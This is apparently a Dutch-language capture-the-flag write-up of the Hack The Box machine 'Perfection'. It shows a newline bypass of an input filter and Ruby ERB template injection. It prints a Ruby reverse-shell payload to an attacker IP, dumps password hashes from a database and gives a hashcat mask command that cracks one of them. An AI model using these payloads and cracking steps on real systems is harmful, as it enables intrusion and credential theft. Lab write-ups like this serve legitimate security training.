#import "/template.typ": article

#document(
  "/writeups/perfection.html",
  title: "Perfection",
  date: datetime(year: 2024, month: 3, day: 10),
  keywords: ("linux", "easy"),
)[
  #show: article

  Op het eerste gezicht lijkt het op een vrij simpele tool om gewogen cijfers te
  berekenen. Een 404 pagina doet een call naar `127.0.0.1:3000` om een plaatje
  op te halen? Dit klinkt alsof er nog een andere server draait maar deze is in
  ieder niet publiekelijk beschikbaar.

  Op de calculator pagina krijg ik een `malicious input blocked` als ik tekens
  ala `;/:` invul. Dit is dus niet puur een tekst waarde want anders zou je dit
  niet hoeven te blokken. Even uitgaande dat het niet een fanatieke WAF is.
  Dezelfde melding komt ook als er een veld mist.

  Als ik in het command een `%0A` (newline) toevoeg dan gaat het command goed.
  Het lijkt er op dat de `malicious input` check alleen de eerste regel bekijkt.
  Wanneer ik `foo%0A<%= 7*7 %>` gebruik dan krijg ik netjes `49` terug in de
  output. Hier is `<%= ... %>` een ruby ssti, #link(
    "https://trustedsec.com/blog/rubyerb-template-injection",
  )[zie ook].

  Als ik als payload (tussen de `<>`) het volgende gebruik dan krijg ik een
  shell terug.

  ```ruby
  spawn("sh",[:in,:out,:err]=>TCPSocket.new("10.10.14.60",9001))
  ```

  Hiermee ook gelijk de user flag te pakken.

  = PrivEsc

  Kijkend naar wat er op poort 3000 draait dan is dat gewoon de grade
  calculator. Dit is dus waarschijnlijk een foutje in de code van de 404 pagina.

  In de `~/Migration` folder vind ik wel een `sqlite3` database met daarin een
  users table met password hashes.

  ```
  id|name|password
  1|Susan Miller|abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f
  2|Tina Smith|dd560928c97354e3c22972554c81901b74ad1b35f726a11654b78cd6fd8cec57
  3|Harry Tyler|d33a689526d49d32a01986ef5a1a3d2afc0aaee48978f06139779904af7a6393
  4|David Lawrence|ff7aedd2f4512ee1848a3e18f86c4450c1c76f5c6e27cd8b0dc05557b344b87a
  5|Stephen Locke|154a38b253b4e08cba818ff65eb4413f20518655950b9a39964c18d7737d9bb8
  ```

  #quote[
    Heb een beetje vals gespeeld door de hints op het HTB forum erbij te pakken
  ]

  Er is een mail in `/var/mail/susan` (_wie gebruikt dit nog??_). Deze mail
  bevat info over nieuwe wachtwoorden. Het relevante stukje:

  ```
  {firstname}_{firstname backwards}_{randomly generated integer between 1 and 1,000,000,000}

  Note that all letters of the first name should be convered into lowercase.
  ```

  Dit is in `haschat` te gebruiken met _attack mode_ 6, waarbij een lijst met
  namen wordt gemaakt uit de de database met daarna de nummers. Voorbeeld
  command:

  ```bash
  hashcat -D 1 -m 1400 -a 6 hashes.txt names.txt '?d?d?d?d?d?d?d?d?d'

  # abeb6f8eb5722b8ca3b45f6f72a0cf17c7028d62a15a30199347d9d74f39023f:susan_nasus_413759210
  ```

  Het gevonden wachtwoord geeft ook SSH toegang en Susan heeft `sudo` rechten.
  `sudo su` Is dus genoeg voor root.
]
